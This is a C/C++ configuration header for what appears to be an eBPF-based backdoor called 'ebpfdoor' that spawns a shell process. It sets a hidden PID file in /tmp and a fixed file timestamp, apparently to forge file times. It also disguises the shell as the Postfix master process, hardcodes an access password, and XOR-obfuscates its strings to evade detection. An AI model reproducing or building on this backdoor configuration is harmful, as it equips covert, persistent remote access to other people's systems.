#pragma once

#include "mdk_v0.1.0.hpp"

// ------------------[CONFIG]---------------------

#define PROCESS_NAME "ebpfdoor"
#define FORK_PROCESS_NAME "ebpfshell"

// -----------------------------------------------

#ifndef PID_PATH
#define PID_PATH "/tmp/.door.pid"
#endif

#ifndef FILE_AM_TIME
#define FILE_AM_TIME 1225394236
#endif

#ifndef FORK_PROCESS_NAME
#define FORK_PROCESS_NAME "/usr/libexec/postfix/master"
#endif

#ifndef PASSWORD
#define PASSWORD "justforfun"
#endif

#ifndef MAX_CMD_LEN
#define MAX_CMD_LEN 1024
#endif

// -----------------------------------------------

#define CFG_PROCESS_NAME MDK_PRNG_XOR_OBFA(PROCESS_NAME)
#define CFG_PID_PATH MDK_PRNG_XOR_OBFA(PID_PATH).c_str()
#define CFG_FORK_PROCESS_NAME MDK_PRNG_XOR_OBFA(FORK_PROCESS_NAME)
#define CFG_PASSWORD MDK_PRNG_XOR_OBFA(PASSWORD).c_str()